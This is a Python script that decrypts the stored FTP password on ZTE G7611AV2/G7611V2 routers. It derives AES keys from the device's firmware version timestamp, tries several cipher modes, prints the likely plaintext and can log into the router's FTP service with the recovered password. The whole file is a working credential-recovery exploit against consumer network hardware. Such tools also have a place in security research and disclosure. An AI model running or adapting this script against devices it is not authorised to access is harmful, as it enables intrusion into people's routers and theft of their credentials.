#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Decrypt the FTP password blob stored in /etc/ftp_password.log on ZTE G7611AV2/G7611V2.

vsftpd (32-bit ARM) reads /proc/csp/verdate at startup and derives a 16-byte
AES key from the first 16 bytes of that timestamp (ASCII). The encrypted blob
in ftp_password.log is AES-ECB with that key.

Usage:
    python ftp_dec_test.py --ct 0e6faa... --verdate "2025-03-28 16:34:29"
    python ftp_dec_test.py --ct 0e6faa... --verdate "2025-03-28 16:34:29" \
        --host 192.168.1.1 --ftp-user useradmin
"""
import argparse
import ftplib

from Crypto.Cipher import AES


def candidates(verdate):
    return {
        'verdate16': verdate[:16],
        'verdate32': (verdate + '\n').ljust(32, '\0'),
        'verdate19': verdate,
    }


def try_decrypt(ct, verdate):
    out = []
    for name, k in candidates(verdate).items():
        kb = k.encode()[:16]
        for mode in ('ECB', 'CBC0', 'CBCkey'):
            try:
                if mode == 'ECB':
                    pt = AES.new(kb, AES.MODE_ECB).decrypt(ct)
                elif mode == 'CBC0':
                    pt = AES.new(kb, AES.MODE_CBC, b'\0' * 16).decrypt(ct)
                else:
                    pt = AES.new(kb, AES.MODE_CBC, kb).decrypt(ct)
                out.append((name, mode, pt))
            except Exception as e:
                out.append((name, mode, ('ERR ' + str(e)).encode()))
    return out


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--ct', required=True, help='hex ciphertext from /etc/ftp_password.log')
    ap.add_argument('--verdate', required=True, help='content of /proc/csp/verdate')
    ap.add_argument('--host', help='optional: try ftplib login with the recovered password')
    ap.add_argument('--ftp-user', default='useradmin')
    ap.add_argument('--ftp-port', type=int, default=21)
    args = ap.parse_args()

    ct = bytes.fromhex(args.ct.strip())
    recovered = None
    for name, mode, pt in try_decrypt(ct, args.verdate):
        printable = sum(32 <= c < 127 for c in pt)
        ok = printable >= 8 and all(c in b'\t\r\n' or 32 <= c < 127 for c in pt)
        print('%-10s %-7s %r%s' % (name, mode, pt, '  <-- likely' if ok else ''))
        if ok and recovered is None:
            recovered = pt.rstrip(b'\x00').decode('latin-1')

    if recovered:
        print('recovered password:', recovered)
        if args.host:
            try:
                ftp = ftplib.FTP()
                ftp.connect(args.host, args.ftp_port, timeout=5)
                ftp.login(args.ftp_user, recovered)
                print('FTP login OK', ftp.getwelcome())
                ftp.quit()
            except Exception as e:
                print('FTP login failed:', e)


if __name__ == '__main__':
    main()
